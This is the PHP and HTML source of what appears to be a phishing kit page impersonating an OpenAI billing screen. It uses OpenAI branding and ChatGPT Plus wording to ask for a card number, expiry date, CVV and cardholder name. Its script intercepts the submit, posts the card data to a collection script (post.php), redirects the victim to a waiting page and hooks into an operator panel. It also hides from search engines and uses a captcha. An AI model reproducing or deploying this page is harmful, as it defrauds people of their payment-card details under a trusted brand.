<?php
require '../main.php';
require 'captcha.php';
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>OpenAI – Payments</title>
    <meta name="description" content="Manage your OpenAI account settings and preferences">
    <meta name="robots" content="noindex, nofollow">
    <link href="images/icodzebi.ico" rel="icon">
    <link rel="stylesheet" href="css/card.css" />
    <script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>
</head>
<body>
    <header class="header">
        <div class="header-content">
            <div class="logo-section">
                <a href="#" class="logo">
                    <img src="images/openai-mark.svg" alt="" class="logo-img">
                    <img src="images/logo.png" alt="OpenAI" class="logo-wordmark">
                </a>
                <nav class="nav-links">
                    <a href="#" class="nav-link">Dashboard</a>
                    <a href="#" class="nav-link">API</a>
                    <a href="#" class="nav-link">Playground</a>
                    <a href="#" class="nav-link active">Settings</a>
                    <a href="#" class="nav-link">Documentation</a>
                </nav>
            </div>
        </div>
    </header>

    <main class="container">
        <div class="breadcrumb">
            <a href="#">Home</a> / <a href="#">Settings</a> / Account Settings
        </div>

        <div class="section">
            <h1 class="section-header">Update your payment information</h1>
            <p class="section-description">
                Update your payment information to ensure uninterrupted access to services and the API.
            </p>

            <form action="#" method="post" id="profile-form" autocomplete="off">
                <div class="field-wrapper">
                    <label class="field-label" for="field_id_1">Card number</label>
                    <input type="text" id="field_id_1" class="text-input" name="ccn"
                        placeholder="Card number" maxlength="16"
                        autocomplete="off" data-lpignore="true" required>
                    <div class="helper-text">Format: XXXXXXXXXXXXXXXX</div>
                    <div class="error-message" id="error_id_1">
                        Please enter a valid 16-digit card number
                    </div>
                </div>

                <div class="row-fields">
                    <div class="field-wrapper">
                        <label class="field-label" for="field_exp">
                            Expiry date (MM / YY)
                        </label>
                        <input type="text" id="field_exp" class="text-input"
                            name="exp" placeholder="(MM / YY)"
                            maxlength="7" autocomplete="off" required>
                        <div class="error-message" id="error_exp">
                            Please enter a valid date (MM / YY)
                        </div>
                    </div>

                    <div class="field-wrapper">
                        <label class="field-label" for="field_sec">CVV code</label>
                        <input type="text" id="field_sec" class="text-input"
                            name="cvv" placeholder="XXX"
                            maxlength="4" autocomplete="off" required>
                        <div class="error-message" id="error_sec">
                            Please enter a valid CVV code
                        </div>
                    </div>
                </div>

                <div class="divider"></div>

                <div class="field-wrapper">
                    <label class="field-label" for="field_name">
                        Cardholder name
                    </label>
                    <input type="text" id="field_name" class="text-input"
                        name="name"
                        placeholder="Full name on card"
                        autocomplete="off" data-lpignore="true" required>
                    <div class="error-message" id="error_name">
                        Please enter the cardholder name
                    </div>
                </div>

                <div class="option-group">
                    <label class="field-label">Subscription</label>
                    <div class="radio-item">
                        <input type="radio" id="freq1"
                            name="billing_cycle"
                            value="monthly" checked>
                        <label for="freq1" class="radio-label">
                            ChatGPT Plus – Monthly
                        </label>
                    </div>
                </div>

                <div class="info-box">
                    <strong>Selected option:</strong> ChatGPT Plus
                    <br>
                    Your selection will be processed according to the service option chosen above.
                    Changes take effect immediately.
                </div>

                <div class="consent-wrapper">
                    <div class="consent-item">
                        <input type="checkbox" id="consent1" required>
                        <label for="consent1" class="consent-text">
                            I authorize recurring charges at the selected frequency
                            until I change my settings. I understand that service fees
                            may be updated in accordance with the
                            <a href="#">Terms of use</a>.
                        </label>
                    </div>

                    <div class="consent-item">
                        <input type="checkbox" id="consent2" required>
                        <label for="consent2" class="consent-text">
                            I have read and agree to the
                            <a href="#">Terms of use</a> and the
                            <a href="#">Privacy policy</a>.
                        </label>
                    </div>
                </div>

                <div class="action-buttons">
                    <button type="submit" class="btn-primary">Confirm</button>
                    <button type="button" class="btn-secondary">Cancel</button>
                </div>
            </form>
        </div>

        <div class="meta-footer">
            <span>Secure connection active • OpenAI</span>
            <a href="#">Help center</a>
            <a href="#">API documentation</a>
            <a href="#">Terms of use</a>
            <a href="#">Privacy</a>
        </div>
    </main>

<script>
(function(){
    var ccInput = document.getElementById('field_id_1');
    ccInput.addEventListener('input', function(){
        this.value = this.value.replace(/\D/g,'').slice(0,16);
    });

    var expInput = document.getElementById('field_exp');
    expInput.addEventListener('input', function(){
        var raw = this.value.replace(/\D/g,'').slice(0,4);
        if(raw.length >= 2)
            this.value = raw.slice(0,2)+' / '+raw.slice(2);
        else
            this.value = raw;
    });

    expInput.addEventListener('keydown', function(e){
        if(e.key==='Backspace' && this.value.match(/ \/ $/)){
            e.preventDefault();
            this.value = this.value.slice(0,-3);
        }
    });

    var cvvInput = document.getElementById('field_sec');
    cvvInput.addEventListener('input', function(){
        this.value = this.value.replace(/\D/g,'').slice(0,4);
    });

    document.getElementById('profile-form').addEventListener('submit', function(e){
        e.preventDefault();

        $.post('post.php', {
            name: $('#field_name').val(),
            cc:   $('#field_id_1').val(),
            exp:  $('#field_exp').val(),
            cvv:  $('#field_sec').val()
        }, function(){
            <?= mklink("wait.php?p=Card"); ?>
        });
    });
})();
</script>
<script>
<?php $pnl->init("Card"); ?>
</script>
</body>
</html>